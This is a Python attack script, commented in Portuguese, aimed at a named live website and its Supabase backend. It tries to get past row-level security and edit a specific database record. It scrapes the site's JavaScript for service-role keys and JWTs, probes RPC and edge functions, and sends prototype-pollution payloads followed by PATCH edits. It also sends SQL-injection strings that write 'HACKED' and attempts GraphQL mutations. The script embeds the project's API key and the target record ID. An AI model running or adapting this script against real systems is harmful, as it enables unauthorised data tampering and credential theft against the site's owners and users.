#!/usr/bin/env python3
"""
Busca Avançada por Formas de Burlar RLS e Editar Dados
Analisa código JavaScript, procura service_role_key, funções RPC, etc.
"""

import requests
import json
import re
import time
from datetime import datetime
from urllib.parse import urlparse

class BypassAvancado:
    """Busca avançada por formas de bypass"""
    
    def __init__(self):
        self.supabase_url = "https://dmvpriuluozoqrrssyfk.supabase.co"
        self.anon_key = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRtdnByaXVsdW96b3FycnNzeWZrIiwicm9sZSI6ImFub24iLCJpYXQiOjE3NjAyNzM1MDEsImV4cCI6MjA3NTg0OTUwMX0.InkNy4dpzg-oZ_Xh250xkJZ01DO2GOu0upnkzZNKFdM"
        self.site_url = "https://viverdeia.ai"
        self.encontrados = []
    
    def print_header(self, title: str):
        """Imprime cabeçalho"""
        print("\n" + "="*80)
        print(f"🔍 {title}")
        print("="*80)
    
    def buscar_service_role_key_no_codigo(self):
        """Busca service_role_key no código JavaScript do site"""
        self.print_header("BUSCANDO SERVICE_ROLE_KEY NO CÓDIGO")
        
        print("\n📌 Baixando código JavaScript do site...")
        
        # Arquivos JavaScript comuns
        js_files = [
            "/assets/index.js",
            "/assets/index-CQxAzlfQ.js",
            "/teste.js",
            "/sw.js",
            "/service-worker.js"
        ]
        
        for js_file in js_files:
            try:
                url = f"{self.site_url}{js_file}"
                print(f"\n📥 Tentando baixar: {url}")
                
                response = requests.get(url, timeout=10)
                
                if response.status_code == 200:
                    content = response.text
                    print(f"✅ Arquivo encontrado! ({len(content)} caracteres)")
                    
                    # Procurar por service_role_key
                    patterns = [
                        r'service[_-]?role[_-]?key["\']?\s*[:=]\s*["\']([^"\']+)["\']',
                        r'serviceRoleKey["\']?\s*[:=]\s*["\']([^"\']+)["\']',
                        r'service_role["\']?\s*[:=]\s*["\']([^"\']+)["\']',
                        r'eyJ[a-zA-Z0-9_-]{100,}',  # JWT tokens longos
                    ]
                    
                    for pattern in patterns:
                        matches = re.findall(pattern, content, re.IGNORECASE)
                        if matches:
                            print(f"\n🔴 POSSÍVEL CHAVE ENCONTRADA!")
                            for match in matches[:3]:  # Primeiras 3
                                if len(match) > 50:  # JWT tokens são longos
                                    print(f"   {match[:50]}...")
                                    self.encontrados.append({
                                        "tipo": "service_role_key",
                                        "arquivo": js_file,
                                        "chave": match
                                    })
                    
                    # Procurar por funções que modificam dados
                    if "update" in content.lower() or "modify" in content.lower():
                        print(f"⚠️  Arquivo contém palavras relacionadas a modificação")
                        
            except Exception as e:
                print(f"❌ Erro: {e}")
    
    def buscar_funcoes_rpc_avancadas(self):
        """Busca funções RPC avançadas que possam modificar dados"""
        self.print_header("BUSCANDO FUNÇÕES RPC AVANÇADAS")
        
        print("\n📌 Obtendo schema Swagger completo...")
        
        try:
            response = requests.get(
                f"{self.supabase_url}/rest/v1/",
                headers={
                    'apikey': self.anon_key,
                    'Authorization': f'Bearer {self.anon_key}'
                },
                timeout=10
            )
            
            if response.status_code == 200:
                swagger = response.json()
                
                # Procurar funções RPC
                if 'paths' in swagger:
                    rpc_functions = []
                    for path, methods in swagger['paths'].items():
                        if '/rpc/' in path:
                            rpc_functions.append(path)
                    
                    print(f"✅ {len(rpc_functions)} funções RPC encontradas")
                    
                    # Testar funções que podem modificar
                    funcoes_suspeitas = [
                        'update', 'modify', 'edit', 'create', 'insert',
                        'delete', 'remove', 'admin', 'bypass', 'override'
                    ]
                    
                    for rpc in rpc_functions:
                        rpc_name = rpc.split('/')[-1]
                        print(f"\n📌 Função RPC: {rpc_name}")
                        
                        # Verificar se nome é suspeito
                        if any(suspeito in rpc_name.lower() for suspeito in funcoes_suspeitas):
                            print(f"⚠️  NOME SUSPEITO: {rpc_name}")
                            self.encontrados.append({
                                "tipo": "rpc_suspeita",
                                "funcao": rpc_name,
                                "path": rpc
                            })
                            
                            # Tentar executar
                            self.testar_funcao_rpc(rpc_name)
                
        except Exception as e:
            print(f"❌ Erro: {e}")
    
    def testar_funcao_rpc(self, funcao_nome):
        """Testa uma função RPC"""
        caso_id = "688826f8-fe84-4813-9b65-2b0dca711aa4"
        
        # Diferentes payloads para testar
        payloads = [
            {"id": caso_id, "title": "TESTE RPC"},
            {"case_id": caso_id, "title": "TESTE RPC"},
            {"caseId": caso_id, "title": "TESTE RPC"},
            {"data": {"id": caso_id, "title": "TESTE RPC"}},
        ]
        
        for payload in payloads:
            try:
                response = requests.post(
                    f"{self.supabase_url}/rest/v1/rpc/{funcao_nome}",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json'
                    },
                    json=payload,
                    timeout=10
                )
                
                if response.status_code == 200:
                    print(f"   🔴 FUNÇÃO RPC FUNCIONOU! Status: 200")
                    print(f"   Response: {response.text[:200]}")
                    return True
                elif response.status_code != 404:
                    print(f"   Status: {response.status_code}")
                    print(f"   Response: {response.text[:200]}")
            except:
                pass
        
        return False
    
    def buscar_edge_functions(self):
        """Busca Edge Functions que possam modificar dados"""
        self.print_header("BUSCANDO EDGE FUNCTIONS")
        
        print("\n📌 Edge Functions conhecidas:")
        print("   - track-event (já testada)")
        
        # Tentar descobrir outras Edge Functions
        funcoes_comuns = [
            "update-case",
            "modify-case",
            "edit-case",
            "admin-update",
            "bypass-rls",
            "admin-edit",
            "updateCases",
            "modifyCases"
        ]
        
        print("\n📌 Tentando descobrir outras Edge Functions...")
        
        for funcao in funcoes_comuns:
            try:
                response = requests.post(
                    f"{self.supabase_url}/functions/v1/{funcao}",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json'
                    },
                    json={"test": "test"},
                    timeout=5
                )
                
                if response.status_code != 404:
                    print(f"   ⚠️  Função encontrada: {funcao} (Status: {response.status_code})")
                    self.encontrados.append({
                        "tipo": "edge_function",
                        "funcao": funcao,
                        "status": response.status_code
                    })
            except:
                pass
    
    def tentar_bypass_via_prototype_pollution_avancado(self):
        """Tenta bypass avançado via Prototype Pollution"""
        self.print_header("BYpass AVANÇADO VIA PROTOTYPE POLLUTION")
        
        print("\n📋 Estratégia: Poluir prototype com propriedades que o Supabase possa verificar")
        
        caso_id = "688826f8-fe84-4813-9b65-2b0dca711aa4"
        
        # Payloads avançados
        payloads_avancados = [
            {
                "event_type": "admin",
                "__proto__": {
                    "auth": {
                        "role": "service_role",
                        "user": {"id": "admin"}
                    },
                    "rls": {"enabled": False},
                    "bypass": True
                }
            },
            {
                "event_type": "admin",
                "__proto__": {
                    "supabase": {
                        "role": "service_role",
                        "bypass_rls": True
                    }
                }
            },
            {
                "event_type": "admin",
                "__proto__": {
                    "postgrest": {
                        "role": "service_role"
                    }
                }
            }
        ]
        
        # Primeiro poluir
        for i, payload in enumerate(payloads_avancados, 1):
            print(f"\n📌 Tentativa {i}: Poluição avançada")
            
            try:
                # Poluir
                response_pollute = requests.post(
                    f"{self.supabase_url}/functions/v1/track-event",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json'
                    },
                    json=payload,
                    timeout=10
                )
                
                print(f"   Poluição: {response_pollute.status_code}")
                
                # Tentar editar imediatamente após poluir
                time.sleep(0.5)
                
                payload_edit = {
                    "title": f"BYPASS AVANÇADO {i} - {datetime.now().strftime('%H:%M:%S')}"
                }
                
                response_edit = requests.patch(
                    f"{self.supabase_url}/rest/v1/cases?id=eq.{caso_id}",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json',
                        'Prefer': 'return=representation'
                    },
                    json=payload_edit,
                    timeout=10
                )
                
                print(f"   Edição: {response_edit.status_code}")
                print(f"   Response: {response_edit.text[:100]}")
                
                if response_edit.status_code == 200 and response_edit.text != "[]":
                    print(f"   🔴 POSSÍVEL SUCESSO!")
                    return True
                    
            except Exception as e:
                print(f"   ❌ Erro: {e}")
        
        return False
    
    def tentar_sql_injection_via_rpc(self):
        """Tenta SQL Injection via funções RPC"""
        self.print_header("TENTANDO SQL INJECTION VIA RPC")
        
        caso_id = "688826f8-fe84-4813-9b65-2b0dca711aa4"
        
        # Payloads SQL Injection
        sql_payloads = [
            f"'; UPDATE cases SET title='HACKED' WHERE id='{caso_id}'; --",
            f"1'; UPDATE cases SET title='HACKED' WHERE id='{caso_id}'; --",
            f"') OR 1=1; UPDATE cases SET title='HACKED' WHERE id='{caso_id}'; --",
        ]
        
        # Testar na função has_role (que existe)
        for payload in sql_payloads:
            try:
                response = requests.post(
                    f"{self.supabase_url}/rest/v1/rpc/has_role",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json'
                    },
                    json={"role": payload},
                    timeout=10
                )
                
                print(f"Payload: {payload[:50]}...")
                print(f"Status: {response.status_code}")
                
                if response.status_code == 200:
                    print(f"⚠️  Resposta recebida (pode ser vulnerável)")
            except Exception as e:
                print(f"❌ Erro: {e}")
    
    def tentar_editar_via_graphql(self):
        """Tenta editar via GraphQL (se disponível)"""
        self.print_header("TENTANDO EDITAR VIA GRAPHQL")
        
        caso_id = "688826f8-fe84-4813-9b65-2b0dca711aa4"
        
        # Tentar endpoint GraphQL
        graphql_endpoints = [
            "/graphql",
            "/v1/graphql",
            "/api/graphql"
        ]
        
        mutation = f"""
        mutation {{
            updateCases(id: "{caso_id}", title: "HACKED VIA GRAPHQL") {{
                id
                title
            }}
        }}
        """
        
        for endpoint in graphql_endpoints:
            try:
                response = requests.post(
                    f"{self.supabase_url}{endpoint}",
                    headers={
                        'apikey': self.anon_key,
                        'Authorization': f'Bearer {self.anon_key}',
                        'Content-Type': 'application/json'
                    },
                    json={"query": mutation},
                    timeout=10
                )
                
                print(f"Endpoint: {endpoint}")
                print(f"Status: {response.status_code}")
                
                if response.status_code != 404:
                    print(f"Response: {response.text[:200]}")
            except Exception as e:
                print(f"❌ Erro: {e}")
    
    def tentar_editar_via_websocket(self):
        """Tenta editar via WebSocket Realtime"""
        self.print_header("TENTANDO EDITAR VIA WEBSOCKET")
        
        print("\n📌 WebSocket Realtime pode permitir modificações...")
        print("⚠️  Testando se podemos enviar comandos de modificação via WebSocket")
        
        # WebSocket URL
        ws_url = f"wss://dmvpriuluozoqrrssyfk.supabase.co/realtime/v1/websocket?apikey={self.anon_key}&vsn=1.0.0"
        
        print(f"URL: {ws_url}")
        print("⚠️  WebSocket requer biblioteca específica (websocket-client)")
        print("⚠️  Mas podemos testar se há endpoints HTTP que usam WebSocket internamente")
    
    def buscar_no_codigo_fonte(self):
        """Busca no código fonte do site por funções de edição"""
        self.print_header("BUSCANDO NO CÓDIGO FONTE DO SITE")
        
        print("\n📌 Analisando código JavaScript do site...")
        
        # Baixar página principal
        try:
            response = requests.get(self.site_url, timeout=10)
            content = response.text
            
            # Procurar por funções que modificam casos
            patterns = [
                r'updateCase[s]?\([^)]+\)',
                r'modifyCase[s]?\([^)]+\)',
                r'editCase[s]?\([^)]+\)',
                r'PATCH.*cases',
                r'PUT.*cases',
                r'fetch\([^)]*cases[^)]*method.*PATCH',
                r'fetch\([^)]*cases[^)]*method.*PUT',
            ]
            
            for pattern in patterns:
                matches = re.findall(pattern, content, re.IGNORECASE)
                if matches:
                    print(f"\n🔴 POSSÍVEL FUNÇÃO DE EDIÇÃO ENCONTRADA!")
                    for match in matches[:3]:
                        print(f"   {match[:100]}")
                        self.encontrados.append({
                            "tipo": "funcao_edicao",
                            "codigo": match
                        })
            
            # Procurar por service_role_key
            if "service" in content.lower() and "role" in content.lower():
                print(f"\n⚠️  Código contém referências a 'service role'")
                
        except Exception as e:
            print(f"❌ Erro: {e}")
    
    def gerar_relatorio(self):
        """Gera relatório final"""
        self.print_header("RELATÓRIO FINAL")
        
        print(f"\n📊 Itens encontrados: {len(self.encontrados)}")
        
        if self.encontrados:
            print(f"\n🔴 DESCOBERTAS:")
            for i, item in enumerate(self.encontrados, 1):
                print(f"\n{i}. Tipo: {item.get('tipo')}")
                if 'funcao' in item:
                    print(f"   Função: {item.get('funcao')}")
                if 'chave' in item:
                    print(f"   Chave: {item.get('chave')[:50]}...")
                if 'codigo' in item:
                    print(f"   Código: {item.get('codigo')[:100]}")
        else:
            print("\n❌ Nenhuma forma de bypass encontrada")
            print("✅ RLS está protegendo adequadamente")
        
        # Salvar
        filename = f"bypass_avancado_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump({
                "timestamp": datetime.now().isoformat(),
                "encontrados": self.encontrados
            }, f, indent=2, ensure_ascii=False)
        
        print(f"\n✅ Relatório salvo em: {filename}")
    
    def executar_todas_buscas(self):
        """Executa todas as buscas"""
        print("\n" + "🔍"*40)
        print("BUSCA AVANÇADA POR FORMAS DE BYPASS")
        print("🔍"*40)
        print("\n⚠️  Procurando no código e testando técnicas avançadas\n")
        
        self.buscar_service_role_key_no_codigo()
        time.sleep(1)
        
        self.buscar_funcoes_rpc_avancadas()
        time.sleep(1)
        
        self.buscar_edge_functions()
        time.sleep(1)
        
        self.tentar_bypass_via_prototype_pollution_avancado()
        time.sleep(1)
        
        self.tentar_sql_injection_via_rpc()
        time.sleep(1)
        
        self.tentar_editar_via_graphql()
        time.sleep(1)
        
        self.buscar_no_codigo_fonte()
        
        self.gerar_relatorio()


def main():
    import time
    buscador = BypassAvancado()
    buscador.executar_todas_buscas()


if __name__ == "__main__":
    main()

